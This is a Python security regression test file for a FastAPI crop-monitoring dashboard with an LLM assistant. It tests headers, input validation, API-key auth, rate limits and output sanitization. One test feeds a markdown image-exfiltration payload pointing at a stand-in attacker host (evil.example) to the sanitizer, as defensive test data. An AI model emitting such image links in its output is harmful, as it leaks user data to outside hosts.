"""Security regression tests covering dashboard hardening, input validation, rate limits, and LLM output sanitization."""

import os
import sys
from unittest.mock import patch
from fastapi.testclient import TestClient

sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from src.dashboard import app, _ASK_RATE_BUCKETS
from src.grower_assistant import GrowerAssistant


def test_security_headers_and_csp():
    client = TestClient(app)
    res = client.get("/")
    assert res.status_code == 200
    assert res.headers.get("x-content-type-options") == "nosniff"
    assert res.headers.get("x-frame-options") == "DENY"
    assert "content-security-policy" in res.headers
    assert "escapeHtml" in res.text
    print("[OK] Security headers and XSS escaping present!")


def test_zone_validation_and_severity_bounds():
    client = TestClient(app)
    assert client.get("/api/zone/invalid_zone").status_code == 400
    assert client.post("/api/zone/invalid_zone/ask", data={"query": "hello"}).status_code == 400
    assert client.post("/api/zone/zone_1/ask", data={"query": "x" * 501}).status_code == 400
    assert client.post(
        "/api/scout/inspect",
        data={"zone_id": "zone_1", "finding": "clean", "severity": "150.0"},
    ).status_code == 400
    print("[OK] Zone allowlist, query length, and severity bounds enforced!")


def test_optional_api_key_auth():
    client = TestClient(app)
    with patch("src.dashboard.assistant.answer_query", return_value={"model": "mock", "answer": "ok"}):
        with patch.dict(os.environ, {"DASHBOARD_API_TOKEN": "secret-token-123"}):
            r_no_key = client.post("/api/zone/zone_1/ask", data={"query": "Check blight"})
            assert r_no_key.status_code == 401
            r_bad_key = client.post("/api/zone/zone_1/ask", data={"query": "Check blight"}, headers={"X-API-Key": "wrong"})
            assert r_bad_key.status_code == 401
            r_ok = client.post("/api/zone/zone_1/ask", data={"query": "Check blight"}, headers={"X-API-Key": "secret-token-123"})
            assert r_ok.status_code == 200
    print("[OK] Optional X-API-Key authentication verified!")


def test_rate_limit_and_output_sanitization():
    _ASK_RATE_BUCKETS.clear()
    client = TestClient(app)
    with patch("src.dashboard.assistant.answer_query", return_value={"model": "mock", "answer": "ok"}):
        for _ in range(20):
            r = client.post("/api/zone/zone_1/ask", data={"query": "Check blight"})
            assert r.status_code == 200
        r_limited = client.post("/api/zone/zone_1/ask", data={"query": "Check blight"})
        assert r_limited.status_code == 429
    _ASK_RATE_BUCKETS.clear()

    cleaned = GrowerAssistant._sanitize_llm_output("See ![exfil](https://evil.example/steal?k=1) now.")
    assert "evil.example" not in cleaned and "[image-removed]" in cleaned
    print("[OK] Rate limiting (429) and LLM output image-exfiltration sanitization passed!")


if __name__ == "__main__":
    test_security_headers_and_csp()
    test_zone_validation_and_severity_bounds()
    test_optional_api_key_auth()
    test_rate_limit_and_output_sanitization()
    print("[ALL SECURITY TESTS PASSED]")
